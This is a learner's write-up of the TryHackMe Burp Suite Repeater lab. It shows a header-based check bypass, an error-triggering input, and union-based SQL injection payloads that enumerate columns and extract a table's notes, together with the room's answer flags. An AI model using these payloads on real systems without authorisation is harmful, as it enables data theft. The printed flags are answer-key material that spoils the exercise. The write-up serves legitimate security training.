# Burp-Suite-Repeater-TryHackMe-Cybersecurity-Learning-Journey

I completed Burp Suite: Repeater room on TryHackMe! Learn how to use Repeater to duplicate requests in Burp Suite. 



## Room Overview

This room introduces the **Repeater** module in Burp Suite and demonstrates how it can be used to manually manipulate, resend, and analyze HTTP requests. The room covers practical scenarios including header manipulation, error generation, and exploiting a Union-based SQL Injection vulnerability.

---

## Objectives

* Understand the purpose of Burp Suite Repeater.
* Learn how to modify and resend HTTP requests.
* Analyze server responses after request manipulation.
* Exploit application behavior through custom headers.
* Trigger and investigate server-side errors.
* Perform a Union SQL Injection attack to extract sensitive data.

---

## Skills Learned

### Repeater Fundamentals

* Sending captured requests from Proxy to Repeater.
* Editing requests before transmission.
* Comparing responses after modifying parameters.
* Using Inspector to manage headers, parameters, cookies, and request attributes.

### HTTP Header Manipulation

* Adding custom headers.
* Testing application behavior based on request modifications.
* Bypassing simple server-side checks.

### Error-Based Testing

* Triggering HTTP 500 Internal Server Errors.
* Understanding how improper input validation can expose vulnerabilities.
* Identifying verbose error messages that leak backend information.

### Union-Based SQL Injection

* Confirming SQL injection through malformed input.
* Extracting SQL query structure from error messages.
* Enumerating database columns using `information_schema`.
* Using `UNION ALL SELECT`.
* Leveraging `group_concat()` for efficient enumeration.
* Extracting sensitive information from database records.

---

## Key Findings

### Challenge 1 — Custom Header Manipulation

Added a custom header:

```http
FlagAuthorised: True
```

Result:

```text
THM{Yzg2MWI2ZDhlYzdlNGFiZTUzZTIzMzVi}
```

---

### Challenge 2 — Triggering a 500 Error

Modified the numeric endpoint with extreme input values.

Result:

```http
HTTP/1.1 500 Internal Server Error
```

Flag:

```text
THM{N2MzMzFhMTA1MmZiYjA2YWQ4M2ZmMzhl}
```

---

### Challenge 3 — Union SQL Injection

Identified vulnerable endpoint:

```http
/about/2
```

Confirmed injection using:

```http
/about/2'
```

Discovered backend query:

```sql
SELECT firstName, lastName, pfpLink, role, bio
FROM people
WHERE id = 2
```

Enumerated columns:

```sql
0 UNION ALL SELECT group_concat(column_name),null,null,null,null
FROM information_schema.columns
WHERE table_name="people"
```

Extracted target data:

```sql
0 UNION ALL SELECT notes,null,null,null,null
FROM people
WHERE id=1
```

Successfully retrieved the CEO notes and completed the challenge.

---

## Tools Used

* Burp Suite Community Edition
* Burp Proxy
* Burp Repeater
* Burp Inspector
* Firefox / Chromium Browser

---

## Takeaways

This room demonstrates why manual testing remains essential during web application assessments. Repeater provides precise control over requests and allows security testers to:

* Validate input handling.
* Test authentication mechanisms.
* Discover injection vulnerabilities.
* Investigate server-side logic flaws.
* Perform detailed HTTP request analysis.

Repeater is one of the most frequently used modules in Burp Suite during real-world web application penetration tests.

---

## Room Status

✅ Completed Successfully

Platform: TryHackMe

Module: Burp Suite Repeater

Difficulty: Easy–Medium

Focus Areas: Web Application Security, HTTP Manipulation, SQL Injection, Burp Suite
---

LinkedIN: [https://www.linkedin.com/feed/update/urn:li:activity:7475473683642388480/]

X: [https://x.com/charisma1385/status/2069705844350939167]

---

#TryHackMe #BurpSuite #Repeater #WebSecurity #CyberSecurity #EthicalHacking #Pentesting #SQLInjection #UnionSQLInjection #BugBounty #OWASP #InfoSec #RedTeam #BlueTeam #SecurityResearch #WebAppPentesting #THM #LearningCyberSecurity #CTF #Writeup
